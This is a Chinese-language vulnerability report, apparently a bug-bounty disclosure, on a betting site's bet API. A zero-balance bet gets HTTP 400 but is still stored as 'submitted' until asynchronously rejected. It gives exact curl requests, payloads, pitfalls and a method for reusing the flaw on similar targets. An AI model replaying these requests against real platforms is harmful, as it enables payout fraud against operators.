# biggerz 体育下注 /_sb_api/api/v3/bets：余额门返回 400 但注单仍落库（submitted 存活 → 异步 rejected）

## 一句话结论
零余额账号向 `POST /_sb_api/api/v3/bets` 投**最小合法单**，服务端三次均返回 `HTTP 400 / {"code":103,"original_message":"... bet is more than real balance"}`（余额门确实求值并拒绝），
但回读 `GET /_sb_api/api/v3/bets` 显示三张注单**全部以 `status=submitted` 落库**，`potential_win_amount` 已按 `stake × odds` 计算完成；
其中 1 张约 **1 分 20 秒**后被风险引擎异步改为 `rejected`，另 2 张在投后 40–60 秒回读时仍为 `submitted`。

即：「余额不足」只体现为**前端错误码**，账本侧仍生成真实可参与结算的注单对象，
存在「在风险引擎异步否决前完成赛果结算 → 按 `potential_win` 派彩」的**时序窗口**。
本轮未观测到余额/流水变动，故按 **medium** 上报，**不宣称已上分**。

> 与 `int64max` 溢出型余额绕过（另一条独立发现）不同：本条**不依赖任何数值溢出**，投的就是最小合法金额。

## 前置条件
1. 一个可用的自建账号会话（Cookie 名 `_casino_session`，JWT）。
2. 该账号**全部币种余额为 0**：`GET https://api.biggerz.com/api/player/accounts?compatibility=false` → 45 项 `balance` 与 `available_to_cashout` 全为 0。
3. **注单基线为空**：`GET /_sb_api/api/v3/bets` → `{"data":[],"pagination":{"total":0}}`（没有这一步就无法区分"新落单"与历史单）。
4. 一枚真实可投注标的：`GET /_sb_api/api/v3/matches?bettable=true&match_status=0&sort_by=start_time:asc&limit=20`
   → `main_market`（`id=98`，`specifier="variant=way:three|way:three"`）与 `outcomes[].odds`（如 2200）。
5. **不带 `Authorization` 头**；必须带 `Accept: application/json`（否则 406）；必须 `curl --noproxy '*'` 直连。

## 请求

### 0) 基线两发
```bash
S=https://www.biggerz.com
curl -s --noproxy '*' "$S/_sb_api/api/v3/bets" \
  -H "Cookie: _casino_session=<JWT>" -H 'Accept: application/json'
# → 200 / 71B {"data":[],"pagination":{"total":0,"page":1,"limit":25,"last_page":1}}

curl -s --noproxy '*' 'https://api.biggerz.com/api/player/accounts?compatibility=false' \
  -H "Cookie: _casino_session=<JWT>" -H 'Accept: */*' -H "Referer: https://www.biggerz.com/"
# → 200 / 2119B，45 个币种 balance 与 available_to_cashout 全为 0
```

### 1) 投递（三单同形，仅换真实 match/market 腿）
```bash
curl -sS --noproxy '*' -X POST "https://www.biggerz.com/_sb_api/api/v3/bets" \
  -H 'Accept: application/json' -H 'Content-Type: application/json' \
  -H 'Origin: https://www.biggerz.com' -H 'Referer: https://www.biggerz.com/' \
  -H "X-Idempotency-Key: <uuid>" -H "Cookie: _casino_session=<JWT>" \
  --data-binary '{"meta":{"device_id":"<32hex>","locale":"en"},"bets":[{"stake":{"value":1000,"currency":"EUR"},"selections":[{"match_id":108281927,"market_id":98,"specifier":"variant=way:three|way:three","outcome_id":1928,"odds":2200}]}]}'
```
```text
三次响应全部 HTTP/2 400 / 195B / md5 d1885497ddaa7d85cf17f9fe4841cf3f
{"code":103,"message":"platform_error","data":{
   "original_message":"platform error with code: 111 message: bet is more than real balance",
   "localized_message":"error.platform.insufficient_funds"}}
```

### 2) 决定性回读（紧接着做，别等）
```bash
curl -s --noproxy '*' "https://www.biggerz.com/_sb_api/api/v3/bets" \
  -H "Cookie: _casino_session=<JWT>" -H 'Accept: application/json'
```
```json
200 / 9720B
{"data":[
  {"id":"753e6f5c-...","ref":"1/1","type":"single","stake":{"value":1000,"currency":"EUR","subunits":100},
   "odds":2200,"potential_win_amount":2200,"status":"rejected","win_amount":null,   // 约 1 分 20 秒后被异步改
   "created_at":"2026-11-10T05:03:56.65742Z"},
  {"id":"d4fea795-...","ref":"2/1","status":"submitted","potential_win_amount":2200,"win_amount":null,
   "created_at":"2026-11-10T05:05:25.51714Z"},
  {"id":"45528e66-...","ref":"3/1","status":"submitted","potential_win_amount":2200,"win_amount":null,
   "created_at":"2026-11-10T05:05:35.021305Z"}],
 "pagination":{"total":3,"page":1,"limit":25,"last_page":1}}
```

### 3) 隔 1–2 分钟复读
观察 `status` 从 `submitted` → `rejected` 的推进；若此时仍为 `submitted`，说明存活窗口存在。

## 判据（三条必须同时成立）
1. POST 返回 **HTTP 400** 且 `original_message` 含 `bet is more than real balance`（或等价 `insufficient_funds`）；
2. 回读注单列表**出现新注单**，且 `stake / odds / potential_win_amount / created_at` 与投递一致；
3. `status=submitted`（至少短暂存活）、`win_amount=null`。

三条齐 → 缺陷成立（失败回执 ≠ 账本状态）。
若第 2 条不成立 → 只是普通的下注失败（**不构成缺陷**）。
若余额或流水真实变动、或返回 2xx → 升级，另行定级（那才是上分）。

## 阴性对照与边界（必做，否则会被质疑）
- **账号级下注禁用门**：同一份请求体在 `betting_disabled` 账号上返回 `400 / 54B {"code":100,"message":"betting_disabled"}`。
  这证明零余额账号**确实进到了余额比较分支**，而不是被账号级门挡在外面 → 是本条的关键对照。
- **未产生 2xx**、`win_amount` 全 `null`、未观测余额/流水变动 → 不要宣称已上分。
- **风险引擎是异步的**（约 80 s ~ 2 min）。若在 `rejected` 之后再回读，会误判成"失败即无副作用"；必须在投后**立刻**回读。
- **与溢出型绕过区分**：本条 stake 为最小合法值（1000 = 10.00，`subunits=100`），不涉及 int64max / 负数 / 精度边界。

## 常见失败原因（踩坑清单）
1. **走本机 mitm 代理** → TLS/响应体被改写 → 假阴性。必须 `--noproxy '*'`。
2. **缺 `Accept: application/json`** → 406。
3. **带 `Authorization` 头** → 走了另一套鉴权分支，行为不同；本面只认 Cookie。
4. **用已禁注账号** → `betting_disabled`，永远看不到余额门。
5. **没先取空基线** → 无法区分新落单与历史单。
6. **只发一次就收尾** → 只看到 400 就判"余额门有效"，漏掉落库；必须回读。
7. **投后隔太久才回读** → 全部 `rejected`，会误判为无副作用；要记录 `created_at` 与回读时间的差值。
8. **标的不真实**（match/market/specifier/outcome 不匹配）→ 会在参数校验层被判死，走不到余额门。

## 同类目标复用路径
1. 找「下注/下单 POST 返回业务错误码，但列表 GET 仍能查到该单」的读写分离面。
2. 先建两个账号：一个零余额（测余额门）、一个已禁注（做阴性命中对照）。
3. 投递后**立刻**读列表，记录 `status` 与 `created_at`；再隔 1–2 分钟复读看状态推进。
4. 若发现 `submitted` 存活窗口，再评估该窗口是否跨赛果结算时点（这决定能否从 medium 升级）。
5. 全程不触碰任何他人账号、不制造真实派彩条件。